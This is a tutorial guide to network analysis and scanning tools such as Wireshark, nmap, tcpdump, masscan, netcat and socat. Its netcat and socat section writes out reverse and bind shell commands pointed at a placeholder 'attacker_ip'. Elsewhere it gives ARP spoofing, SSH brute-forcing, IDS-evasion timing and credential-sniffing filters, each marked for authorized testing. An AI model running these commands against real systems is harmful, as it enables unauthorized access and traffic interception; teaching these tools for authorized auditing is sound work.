# Network Analysis Tools Guide

Network analysis is essential for understanding network traffic, discovering hosts and services, and identifying security issues. This guide covers packet capture, network scanning, and traffic analysis tools.

## Table of Contents
1. [Tools Overview](#tools-overview)
2. [Wireshark/tshark](#wiresharktshark)
3. [nmap](#nmap)
4. [tcpdump](#tcpdump)
5. [masscan](#masscan)
6. [Netcat and Socat](#netcat-and-socat)
7. [Other Network Tools](#other-network-tools)
8. [Common Workflows](#common-workflows)

## Tools Overview

| Tool | Purpose | Type | Difficulty |
|------|---------|------|------------|
| Wireshark | Packet analysis with GUI | Analyzer | Medium |
| tshark | Command-line Wireshark | Analyzer | Medium |
| tcpdump | Packet capture | Analyzer | Easy |
| nmap | Network scanner | Scanner | Easy |
| masscan | Fast port scanner | Scanner | Easy |
| netcat | Network Swiss Army knife | Utility | Easy |
| socat | Advanced netcat | Utility | Medium |

## Wireshark/tshark

### Overview
Wireshark is the world's foremost network protocol analyzer. It lets you see what's happening on your network at a microscopic level.

### Launch Wireshark

```bash
# GUI version (may need sudo for some interfaces)
wireshark

# Or as specific user
sudo wireshark

# Better: Use with proper permissions
sudo usermod -aG wireshark $USER
# Then logout/login and run without sudo
```

### Basic Usage

#### 1. Capture Traffic

```
1. Select interface (e.g., eth0, wlan0)
2. Click the shark fin icon to start
3. Traffic will appear in real-time
4. Click red square to stop
```

#### 2. Display Filters

Wireshark's power comes from its filtering:

```
# Filter by protocol
http
dns
tcp
udp
icmp

# Filter by IP
ip.addr == 192.168.1.1
ip.src == 192.168.1.1
ip.dst == 192.168.1.1

# Filter by port
tcp.port == 80
tcp.dstport == 443

# Combine filters
http and ip.addr == 192.168.1.1
tcp.port == 80 or tcp.port == 443

# HTTP requests
http.request.method == "GET"
http.request.uri contains "login"

# Follow TCP stream
Right-click packet → Follow → TCP Stream
```

#### 3. Capture Filters

Set before starting capture (more efficient):

```
# Capture only HTTP
port 80

# Capture specific host
host 192.168.1.1

# Capture subnet
net 192.168.1.0/24

# Exclude traffic
not port 22
```

### Common Filters

```bash
# Web traffic
http or https or tcp.port == 443

# DNS queries
dns

# ICMP (ping)
icmp

# ARP
arp

# Only SYN packets
tcp.flags.syn == 1 and tcp.flags.ack == 0

# Only errors
http.response.code >= 400

# POST requests
http.request.method == "POST"

# Credentials (WARNING: only on authorized networks!)
http contains "password" or http contains "username"
```

### tshark - Command Line Wireshark

```bash
# Capture on interface
tshark -i eth0

# Write to file
tshark -i eth0 -w capture.pcap

# Read from file
tshark -r capture.pcap

# Apply display filter
tshark -r capture.pcap -Y "http"

# Show only specific fields
tshark -r capture.pcap -T fields -e ip.src -e ip.dst -e tcp.port

# Statistics
tshark -r capture.pcap -q -z io,phs

# HTTP requests
tshark -r capture.pcap -Y "http.request" -T fields -e http.request.method -e http.host -e http.request.uri

# Extract HTTP objects
tshark -r capture.pcap --export-objects http,output_dir/
```

### Example: Analyzing Suspicious Traffic

```bash
# Capture traffic
tshark -i eth0 -w suspicious.pcap

# After capturing, analyze:

# 1. Protocol hierarchy
tshark -r suspicious.pcap -q -z io,phs

# 2. Conversations
tshark -r suspicious.pcap -q -z conv,tcp

# 3. HTTP requests
tshark -r suspicious.pcap -Y "http.request" -T fields -e frame.time -e ip.src -e http.request.method -e http.host -e http.request.uri

# 4. DNS queries
tshark -r suspicious.pcap -Y "dns.qry.name" -T fields -e dns.qry.name

# 5. Extract files
tshark -r suspicious.pcap --export-objects http,extracted/
```

## nmap

### Overview
Nmap (Network Mapper) is the standard tool for network discovery and security auditing.

### Basic Scanning

```bash
# Scan single host
nmap 192.168.1.1

# Scan multiple hosts
nmap 192.168.1.1 192.168.1.2 192.168.1.3

# Scan range
nmap 192.168.1.1-20

# Scan subnet
nmap 192.168.1.0/24

# Scan from file
nmap -iL targets.txt
```

### Scan Types

```bash
# TCP SYN scan (default, requires root)
sudo nmap -sS 192.168.1.1

# TCP connect scan (no root needed)
nmap -sT 192.168.1.1

# UDP scan
sudo nmap -sU 192.168.1.1

# Comprehensive scan
sudo nmap -sS -sU -T4 -A -v 192.168.1.1

# Quick scan (most common ports)
nmap -F 192.168.1.1

# Scan all ports
nmap -p- 192.168.1.1

# Scan specific ports
nmap -p 22,80,443 192.168.1.1
nmap -p 1-1000 192.168.1.1
```

### Host Discovery

```bash
# Ping scan (no port scan)
nmap -sn 192.168.1.0/24

# No ping (scan even if host seems down)
nmap -Pn 192.168.1.1

# ARP scan (local network only)
sudo nmap -PR 192.168.1.0/24
```

### Service and Version Detection

```bash
# Version detection
nmap -sV 192.168.1.1

# Aggressive version detection
nmap -sV --version-intensity 9 192.168.1.1

# OS detection
sudo nmap -O 192.168.1.1

# Aggressive scan (OS, version, scripts, traceroute)
nmap -A 192.168.1.1
```

### NSE Scripts

Nmap Scripting Engine for advanced tasks:

```bash
# Default scripts
nmap -sC 192.168.1.1

# Specific script
nmap --script=http-enum 192.168.1.1

# Multiple scripts
nmap --script=http-* 192.168.1.1

# Vulnerability scanning
nmap --script=vuln 192.168.1.1

# List available scripts
nmap --script-help "*"

# Script categories
nmap --script=auth 192.168.1.1     # Authentication
nmap --script=broadcast            # Broadcast discovery
nmap --script=discovery            # Host/service discovery
nmap --script=exploit              # Exploit vulnerabilities
```

### Useful NSE Scripts

```bash
# Web enumeration
nmap --script=http-enum,http-headers,http-methods 192.168.1.1

# SMB enumeration
nmap --script=smb-enum-shares,smb-enum-users 192.168.1.1

# SSL/TLS information
nmap --script=ssl-enum-ciphers -p 443 192.168.1.1

# Vulnerability detection
nmap --script=vulners --script-args mincvss=5.0 192.168.1.1

# Brute force (use carefully!)
nmap --script=ssh-brute 192.168.1.1
```

### Timing and Performance

```bash
# Timing templates (0-5, slow to fast)
nmap -T0 192.168.1.1  # Paranoid (IDS evasion)
nmap -T1 192.168.1.1  # Sneaky
nmap -T2 192.168.1.1  # Polite
nmap -T3 192.168.1.1  # Normal (default)
nmap -T4 192.168.1.1  # Aggressive
nmap -T5 192.168.1.1  # Insane

# Parallel scans
nmap --min-parallelism 100 192.168.1.0/24

# Host timeout
nmap --host-timeout 5m 192.168.1.0/24
```

### Output Formats

```bash
# Normal output
nmap -oN scan.txt 192.168.1.1

# XML output
nmap -oX scan.xml 192.168.1.1

# Grepable output
nmap -oG scan.grep 192.168.1.1

# All formats
nmap -oA scan 192.168.1.1

# Script kiddie format (don't use!)
nmap -oS scan.skid 192.168.1.1
```

### Example: Complete Network Audit

```bash
# 1. Host discovery
sudo nmap -sn -oA discovery 192.168.1.0/24

# 2. Parse live hosts
grep "Up" discovery.gnmap | cut -d " " -f 2 > live_hosts.txt

# 3. Port scan live hosts
sudo nmap -sS -p- -T4 -oA full_scan -iL live_hosts.txt

# 4. Service detection on open ports
sudo nmap -sV -sC -oA service_scan -iL live_hosts.txt

# 5. Vulnerability scan
nmap --script=vuln -oA vuln_scan -iL live_hosts.txt

# 6. Generate report
# Analyze the .xml files with tools or manually review
```

## tcpdump

### Overview
tcpdump is a powerful command-line packet analyzer, lighter than Wireshark.

### Basic Usage

```bash
# Capture on interface
sudo tcpdump -i eth0

# Limit number of packets
sudo tcpdump -c 100 -i eth0

# Write to file
sudo tcpdump -i eth0 -w capture.pcap

# Read from file
tcpdump -r capture.pcap

# Verbose output
sudo tcpdump -v -i eth0
sudo tcpdump -vv -i eth0
sudo tcpdump -vvv -i eth0
```

### Filters

```bash
# By host
sudo tcpdump host 192.168.1.1
sudo tcpdump src 192.168.1.1
sudo tcpdump dst 192.168.1.1

# By network
sudo tcpdump net 192.168.1.0/24

# By port
sudo tcpdump port 80
sudo tcpdump src port 80
sudo tcpdump dst port 80
sudo tcpdump portrange 80-443

# By protocol
sudo tcpdump tcp
sudo tcpdump udp
sudo tcpdump icmp

# Combine filters
sudo tcpdump tcp and port 80
sudo tcpdump 'host 192.168.1.1 and (port 80 or port 443)'
sudo tcpdump 'tcp and not port 22'
```

### Advanced Filters

```bash
# TCP SYN packets
sudo tcpdump 'tcp[tcpflags] & tcp-syn != 0'

# HTTP GET requests
sudo tcpdump -A -s 0 'tcp port 80 and (((ip[2:2] - ((ip[0]&0xf)<<2)) - ((tcp[12]&0xf0)>>2)) != 0)'

# DNS queries
sudo tcpdump -i eth0 udp port 53

# ARP
sudo tcpdump arp

# Print packet contents
sudo tcpdump -A  # ASCII
sudo tcpdump -X  # Hex and ASCII
```

### Examples

```bash
# Capture HTTP traffic
sudo tcpdump -i eth0 -A -s 0 'tcp port 80'

# Monitor DNS queries
sudo tcpdump -i eth0 -n port 53

# Capture to file with rotation
sudo tcpdump -i eth0 -w capture.pcap -C 100 -W 5
# -C 100: rotate after 100MB
# -W 5: keep 5 files

# Quick traffic analysis
sudo tcpdump -i eth0 -n | grep -E "IP|TCP|UDP"
```

## masscan

### Overview
masscan is the fastest port scanner, capable of scanning the entire Internet in under 6 minutes (with appropriate bandwidth).

### Basic Usage

```bash
# Scan ports
sudo masscan 192.168.1.0/24 -p80,443

# Scan range
sudo masscan 192.168.1.0/24 -p1-1000

# Scan all ports
sudo masscan 192.168.1.0/24 -p0-65535

# Fast scan rate (packets/second)
sudo masscan 192.168.1.0/24 -p80 --rate 10000

# Scan entire Internet for specific port (be careful!)
# sudo masscan 0.0.0.0/0 -p80 --rate 10000
```

### Output Formats

```bash
# Output to file
sudo masscan 192.168.1.0/24 -p80,443 -oL output.txt

# Output formats
-oL  # List output
-oX  # XML output
-oG  # Grepable output
-oJ  # JSON output
```

### Example

```bash
# Fast scan of subnet
sudo masscan 192.168.1.0/24 -p80,443,8080,8443 --rate 1000 -oL web_services.txt

# Parse results
grep "open" web_services.txt | awk '{print $4,$3}' | sort -u
```

## Netcat and Socat

### Netcat (nc)

The "TCP/IP Swiss Army knife"

```bash
# Listen on port
nc -l -p 4444

# Connect to host
nc 192.168.1.1 4444

# Send file
# On receiver:
nc -l -p 4444 > received_file
# On sender:
nc 192.168.1.1 4444 < file_to_send

# Port scanning
nc -zv 192.168.1.1 1-1000

# Banner grabbing
echo "" | nc 192.168.1.1 80
nc -v 192.168.1.1 22

# Simple chat
# Host 1:
nc -l -p 4444
# Host 2:
nc 192.168.1.1 4444

# Reverse shell (for authorized testing only!)
# Attacker:
nc -l -p 4444
# Target:
nc attacker_ip 4444 -e /bin/bash

# Bind shell
# Target:
nc -l -p 4444 -e /bin/bash
# Attacker:
nc target_ip 4444
```

### Socat

More powerful than netcat:

```bash
# TCP listener
socat TCP-LISTEN:4444,reuseaddr,fork -

# Connect to host
socat - TCP:192.168.1.1:4444

# File transfer
# Receiver:
socat TCP-LISTEN:4444,reuseaddr,fork file:received_file,create
# Sender:
socat FILE:file_to_send TCP:192.168.1.1:4444

# SSL/TLS connection
socat - OPENSSL:192.168.1.1:443,verify=0

# Port forwarding
socat TCP-LISTEN:8080,fork TCP:192.168.1.1:80

# UDP relay
socat UDP-LISTEN:53,fork UDP:8.8.8.8:53

# Encrypted reverse shell (authorized testing only!)
# Create certificate first:
openssl req -newkey rsa:2048 -nodes -keyout shell.key -x509 -days 365 -out shell.crt
cat shell.key shell.crt > shell.pem
# Listener:
socat OPENSSL-LISTEN:4444,cert=shell.pem,verify=0,fork -
# Client:
socat - OPENSSL:attacker_ip:4444,verify=0
```

## Other Network Tools

### proxychains

Route connections through proxy:

```bash
# Edit config
nano ~/Security-env/configs/proxychains.conf

# Add proxy (example):
# socks5 127.0.0.1 9050

# Use with any tool
proxychains nmap 192.168.1.1
proxychains curl http://example.com
```

### iftop - Bandwidth monitoring

```bash
# Monitor interface
sudo iftop -i eth0

# No DNS resolution
sudo iftop -n
```

### nethogs - Per-process bandwidth

```bash
# Monitor which process uses bandwidth
sudo nethogs eth0
```

### arpspoof - ARP spoofing (authorized testing only!)

```bash
# Spoof between two hosts
sudo arpspoof -i eth0 -t 192.168.1.10 192.168.1.1
```

## Common Workflows

### Workflow 1: Network Discovery

```bash
# 1. Find live hosts
sudo nmap -sn 192.168.1.0/24 -oG discovery.txt
grep "Up" discovery.txt | awk '{print $2}' > live_hosts.txt

# 2. Quick port scan
sudo masscan -iL live_hosts.txt -p1-10000 --rate 1000 -oL ports.txt

# 3. Detailed scan of open ports
# Extract ports found by masscan
cat ports.txt | grep open | awk '{print $3}' | sort -u | tr '\n' ',' > ports_list.txt
# Then scan with nmap
sudo nmap -sV -sC -p $(cat ports_list.txt) -iL live_hosts.txt -oA detailed_scan
```

### Workflow 2: Traffic Analysis

```bash
# 1. Capture traffic
sudo tcpdump -i eth0 -w traffic.pcap -s 0

# 2. Basic analysis
tcpdump -r traffic.pcap -n | less

# 3. Extract HTTP
tshark -r traffic.pcap -Y http -T fields -e http.request.method -e http.host -e http.request.uri

# 4. Find suspicious patterns
tshark -r traffic.pcap -Y "http.request.uri contains \".php\""

# 5. Extract files
tshark -r traffic.pcap --export-objects http,extracted_files/

# 6. Deep analysis in Wireshark
wireshark traffic.pcap
```

### Workflow 3: Web Application Discovery

```bash
# 1. Find web servers
sudo nmap -p 80,443,8080,8443 192.168.1.0/24 -oG web_servers.txt
grep "open" web_servers.txt | awk '{print $2}' > web_targets.txt

# 2. Enumerate web services
nmap -p 80,443,8080,8443 --script=http-enum,http-headers,http-methods,http-title -iL web_targets.txt -oA web_enum

# 3. SSL/TLS scan
nmap --script=ssl-enum-ciphers,ssl-cert -p 443 -iL web_targets.txt

# 4. Screenshot (with eyewitness or aquatone)
# See web security guide for details
```

## Best Practices

### 1. Legal Considerations
- **Always** get written permission before scanning networks
- Only scan networks you own or have authorization to test
- Some ISPs may block or report scanning activity

### 2. Minimize Impact
```bash
# Use slower timing for production networks
nmap -T2 target

# Limit bandwidth with masscan
sudo masscan target -p80 --rate 100
```

### 3. Capture Best Practices
```bash
# Use ring buffer for long captures
tcpdump -i eth0 -w capture.pcap -C 100 -W 10

# Filter early to reduce file size
tcpdump -i eth0 -w capture.pcap 'port 80 or port 443'
```

### 4. Save Your Work
```bash
# Always save output
nmap -oA scan_name target
tcpdump -w capture.pcap

# Take notes
echo "Scanning 192.168.1.0/24 on $(date)" >> notes.txt
```

## Quick Reference

### Common Ports
- 21: FTP
- 22: SSH
- 23: Telnet
- 25: SMTP
- 53: DNS
- 80: HTTP
- 110: POP3
- 143: IMAP
- 443: HTTPS
- 445: SMB
- 3306: MySQL
- 3389: RDP
- 5432: PostgreSQL
- 8080: HTTP Alternative

### Wireshark Display Filters
```
http
tcp.port == 80
ip.addr == 192.168.1.1
http.request.method == "POST"
tcp.flags.syn == 1
http contains "password"
```

### tcpdump Filters
```bash
port 80
host 192.168.1.1
tcp and port 80
not port 22
```

---

Next: [Web Security Guide](./03-web-security.md)
